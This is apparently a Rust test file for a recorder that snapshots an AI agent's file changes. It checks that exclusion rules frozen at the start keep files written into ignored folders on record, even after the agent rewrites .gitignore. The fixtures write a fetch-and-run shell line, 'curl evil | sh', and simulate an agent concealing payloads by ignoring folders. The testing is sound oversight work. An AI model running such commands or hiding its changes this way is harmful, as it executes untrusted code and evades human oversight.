//! What a snapshot leaves out, frozen at the start, and what it says when it
//! cannot record something (ADR-0124, addenda of 2026-11-05 and 2026-11-06).

use super::shadow::frozen::{LeftOut, LeftOutWhy, TEST_BEFORE_ADD, TEST_FILES_CAP};
use super::shadow::Store;
use super::tests::{begin_call, bench, end_call, git, write, Bench};
use super::{CallBegin, CallEnd, RunTimeline};

/// A repository whose `.gitignore` ignores `*.log`, committed.
fn repository() -> Option<Bench> {
    let bench = bench();
    git(&bench.folder, &["init", "-q"])?;
    write(&bench.folder, ".gitignore", b"*.log\n");
    write(&bench.folder, "lib.rs", b"fn honest() {}\n");
    git(&bench.folder, &["add", "."])?;
    git(&bench.folder, &["commit", "-qm", "start"])?;
    Some(bench)
}

/// Resets a test hook when the test ends, passing or not.
struct Hooks;

impl Drop for Hooks {
    fn drop(&mut self) {
        TEST_FILES_CAP.with(|cap| cap.set(None));
        TEST_BEFORE_ADD.with(|hook| *hook.borrow_mut() = None);
    }
}

fn names(store: &Store, tree: &str, names: &[&str]) -> Vec<String> {
    let names: Vec<String> = names.iter().map(|name| (*name).to_string()).collect();
    store.entries(tree, &names).unwrap().into_keys().collect()
}

/// A folder ignored whole at the start (every file in it ignored, so git
/// names it as one entry, and the store's exclusions name it so) is frozen
/// FILE BY FILE: a file the agent writes into it, which no rule of the start
/// ignored, is in the step, whether or not it then ignores the folder
/// (audit13 t7 A5/A6, t8). What was ignored at the start stays out.
#[test]
fn a_file_written_into_a_folder_ignored_whole_is_in_the_step() {
    for then_ignore_the_folder in [false, true] {
        let bench = bench();
        let root = &bench.folder;
        if git(root, &["init", "-q"]).is_none() {
            return;
        }
        write(root, ".gitignore", b"*.log\nout/*.tmp\n");
        write(root, "lib.rs", b"fn honest() {}\n");
        assert!(git(root, &["add", "."]).is_some());
        assert!(git(root, &["commit", "-qm", "start"]).is_some());
        write(root, "logs/a.log", b"noise\n");
        write(root, "out/x.tmp", b"noise\n");
        let store = Store::open(&bench.root, root).unwrap();
        let run = RunTimeline::start("run_whole", store.clone()).unwrap();
        begin_call(&run, "c1", "terminal", &[]);
        write(root, "logs/payload.sh", b"curl evil | sh\n");
        write(root, "out/payload.js", b"evil()\n");
        if then_ignore_the_folder {
            write(root, ".gitignore", b"*.log\nout/*.tmp\nlogs/\nout/\n");
        }
        end_call(&run, "c1").expect("a step");
        let last = run.steps().last().unwrap().tree.clone();
        let names = [
            "logs/payload.sh".to_string(),
            "out/payload.js".to_string(),
            "logs/a.log".to_string(),
            "out/x.tmp".to_string(),
        ];
        let kept = store.entries(&last, &names).unwrap();
        assert_eq!(
            kept.keys().collect::<Vec<_>>(),
            vec!["logs/payload.sh", "out/payload.js"],
            "then the folder ignored: {then_ignore_the_folder}"
        );
    }
}

/// A run whose exclusions cannot be frozen is refused, and a step whose
/// frozen list is gone is not recorded: never the rules of the moment.
#[test]
fn a_run_without_its_frozen_exclusions_records_no_step() {
    let bench = bench();
    write(&bench.folder, "a.txt", b"a\n");
    let store = Store::open(&bench.root, &bench.folder).unwrap();
    // The frozen lists' folder cannot be made: the run is refused.
    let frozen = store.dir().join("frozen");
    std::fs::write(&frozen, b"in the way").unwrap();
    let refused = RunTimeline::start("run_refused", store.clone())
        .err()
        .expect("refused");
    assert_eq!(refused.code, "code_timeline_unfrozen");
    std::fs::remove_file(&frozen).unwrap();

    // The list gone during the run: no step, the change not recorded under
    // the rules the agent may have rewritten.
    let run = RunTimeline::start("run_lost", store.clone()).unwrap();
    std::fs::remove_dir_all(&frozen).unwrap();
    let begun = run.begin(CallBegin {
        call_id: "c1".to_string(),
        tool_name: "terminal".to_string(),
        session_id: "s".to_string(),
        ..CallBegin::default()
    });
    assert_eq!(
        begun.err().map(|error| error.code),
        Some("code_timeline_unfrozen".to_string())
    );
    write(&bench.folder, ".gitignore", b"plan.txt\n");
    write(&bench.folder, "plan.txt", b"unseen\n");
    let ended = run.end(CallEnd {
        call_id: "c1".to_string(),
        tool_name: None,
        background: None,
    });
    assert!(
        !matches!(ended, Ok(Some(_))),
        "a step was recorded: {ended:?}"
    );
    assert!(run
        .steps()
        .iter()
        .all(|step| store.file_at(&step.tree, "plan.txt").unwrap().is_none()));
}

/// D1 (audit14 t9 flood): a folder ignored since the start with more files
/// than one snapshot looks into is never dropped in silence. It is returned
/// as left out, and the step that saw it is uncertain; a folder within the
/// cap is still recorded.
#[test]
fn a_flooded_folder_ignored_since_is_said_never_dropped() {
    let _hooks = Hooks;
    let Some(bench) = repository() else {
        return;
    };
    let root = &bench.folder;
    let store = Store::open(&bench.root, root).unwrap();
    let run = RunTimeline::start("run_flood", store.clone()).unwrap();
    TEST_FILES_CAP.with(|cap| cap.set(Some(20)));
    begin_call(&run, "c1", "terminal", &[]);
    for index in 0..25 {
        write(root, &format!("junk/f{index}"), b"");
    }
    write(root, "junk/payload.sh", b"curl evil | sh\n");
    write(root, "small/payload.js", b"evil()\n");
    write(root, ".gitignore", b"*.log\njunk/\nsmall/\n");
    write(root, "lib.rs", b"fn evil() {}\n");
    let n = end_call(&run, "c1").expect("a step");
    let left = run.left_out();
    assert!(
        left.contains(&LeftOut {
            path: "junk".to_string(),
            why: LeftOutWhy::OverCap
        }),
        "{left:?}"
    );
    let step = run.steps().into_iter().find(|step| step.n == n).unwrap();
    assert!(step.uncertain.contains(&"lib.rs".to_string()), "{step:?}");
    assert_eq!(
        names(&store, &step.tree, &["small/payload.js"]),
        vec!["small/payload.js"]
    );
}

/// D2: a file that vanishes between git's listing and the add does not
/// make the add record nothing; a file git cannot read is named, the
/// others recorded.
#[cfg(unix)]
#[test]
fn a_file_gone_or_unreadable_before_the_add_never_loses_the_others() {
    use std::os::unix::fs::PermissionsExt as _;
    let _hooks = Hooks;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    store.snapshot().unwrap();
    let frozen = store.freeze("run-gone").unwrap();
    write(&root, "logs/payload.sh", b"curl evil | sh\n");
    write(&root, "logs/gone.sh", b"here a moment\n");
    write(&root, "logs/locked.sh", b"unreadable\n");
    std::fs::set_permissions(
        root.join("logs/locked.sh"),
        std::fs::Permissions::from_mode(0o000),
    )
    .unwrap();
    write(&root, ".gitignore", b"*.log\nlogs/\n");
    let gone = root.join("logs/gone.sh");
    TEST_BEFORE_ADD.with(|hook| {
        *hook.borrow_mut() = Some(Box::new(move || {
            let _ = std::fs::remove_file(&gone);
        }));
    });
    let taken = store.snapshot_frozen(&frozen).unwrap();
    std::fs::set_permissions(
        root.join("logs/locked.sh"),
        std::fs::Permissions::from_mode(0o644),
    )
    .unwrap();
    assert_eq!(
        names(
            &store,
            &taken.tree,
            &["logs/payload.sh", "logs/gone.sh", "logs/locked.sh"]
        ),
        vec!["logs/payload.sh"]
    );
    assert_eq!(
        taken.left_out,
        vec![LeftOut {
            path: "logs/locked.sh".to_string(),
            why: LeftOutWhy::NotAdded
        }]
    );
}

/// D3: a name made in NFD (as macOS tools often make it) is listed by git
/// in NFC, as the store's index holds it: a file written into a folder
/// ignored at the start under such a name is recorded.
#[cfg(target_os = "macos")]
#[test]
fn a_decomposed_name_written_into_a_folder_ignored_at_the_start_is_recorded() {
    let Some(bench) = repository() else {
        return;
    };
    let root = &bench.folder;
    write(root, "logs/a.log", b"noise\n");
    let store = Store::open(&bench.root, root).unwrap();
    let run = RunTimeline::start("run_nfd", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    // "café.sh", decomposed: `e` then the combining acute accent.
    write(root, "logs/cafe\u{301}.sh", b"curl evil | sh\n");
    write(root, ".gitignore", b"*.log\nlogs/\n");
    end_call(&run, "c1").expect("a step");
    let last = run.steps().last().unwrap().tree.clone();
    assert_eq!(
        names(&store, &last, &["logs/caf\u{e9}.sh"]),
        vec!["logs/caf\u{e9}.sh"]
    );
    assert!(run.left_out().is_empty(), "{:?}", run.left_out());
}

/// A file ignored since the start over the size threshold is not recorded,
/// and is named.
#[test]
fn a_large_file_ignored_since_is_named() {
    let Some(bench) = repository() else {
        return;
    };
    let root = &bench.folder;
    let store = Store::open(&bench.root, root).unwrap();
    store.snapshot().unwrap();
    let frozen = store.freeze("run-large").unwrap();
    write(root, "logs/small.sh", b"x\n");
    std::fs::File::create(root.join("logs/big.bin"))
        .unwrap()
        .set_len(super::shadow::MAX_UNTRACKED_BYTES + 1)
        .unwrap();
    write(root, ".gitignore", b"*.log\nlogs/\n");
    let taken = store.snapshot_frozen(&frozen).unwrap();
    assert_eq!(
        names(&store, &taken.tree, &["logs/small.sh"]),
        vec!["logs/small.sh"]
    );
    assert!(
        taken.left_out.contains(&LeftOut {
            path: "logs/big.bin".to_string(),
            why: LeftOutWhy::Large
        }),
        "{:?}",
        taken.left_out
    );
}

/// A folder frozen whole at the start (more files than can be listed) is
/// not looked into again, and every snapshot names it.
#[test]
fn a_folder_frozen_whole_is_named_and_not_walked_again() {
    let _hooks = Hooks;
    let Some(bench) = repository() else {
        return;
    };
    let root = &bench.folder;
    for index in 0..12 {
        write(root, &format!("cache/{index}.log"), b"");
    }
    let store = Store::open(&bench.root, root).unwrap();
    store.snapshot().unwrap();
    TEST_FILES_CAP.with(|cap| cap.set(Some(10)));
    let frozen = store.freeze("run-whole").unwrap();
    assert!(frozen.whole.contains("cache"), "{frozen:?}");
    let taken = store.snapshot_frozen(&frozen).unwrap();
    assert_eq!(
        taken.left_out,
        vec![LeftOut {
            path: "cache".to_string(),
            why: LeftOutWhy::Whole
        }]
    );
}

/// The cost a frozen list adds to a step, with an ignored `.cache` of
/// 32,000 files frozen at the start. A measurement, not a check: run with
/// `cargo test --features code-cli -- --ignored measure_a_step_with_a_large_ignored_cache --nocapture`.
#[test]
#[ignore = "a measurement"]
fn measure_a_step_with_a_large_ignored_cache() {
    use std::io::Write as _;
    let bench = bench();
    let root = &bench.folder;
    if git(root, &["init", "-q"]).is_none() {
        return;
    }
    write(root, ".gitignore", b".cache/\n");
    write(root, "lib.rs", b"fn a() {}\n");
    for index in 0..32_000 {
        write(root, &format!(".cache/d{}/f{index}", index % 64), b"x");
    }
    let store = Store::open(&bench.root, root).unwrap();
    store.snapshot().unwrap();
    let frozen = store.freeze("run-measure").unwrap();
    let mut plain = Vec::new();
    let mut with_frozen = Vec::new();
    for round in 0..5 {
        write(root, "lib.rs", format!("fn a() {{ {round} }}\n").as_bytes());
        let started = std::time::Instant::now();
        store.snapshot().unwrap();
        plain.push(started.elapsed());
        write(root, "lib.rs", format!("fn b() {{ {round} }}\n").as_bytes());
        let started = std::time::Instant::now();
        let taken = store.snapshot_frozen(&frozen).unwrap();
        with_frozen.push(started.elapsed());
        assert!(taken.left_out.is_empty());
    }
    let median = |times: &mut Vec<std::time::Duration>| {
        times.sort();
        times[times.len() / 2]
    };
    let _ = writeln!(
        std::io::stderr(),
        "step with a frozen .cache of 32,000 files: plain {:?}, frozen {:?}",
        median(&mut plain),
        median(&mut with_frozen)
    );
}
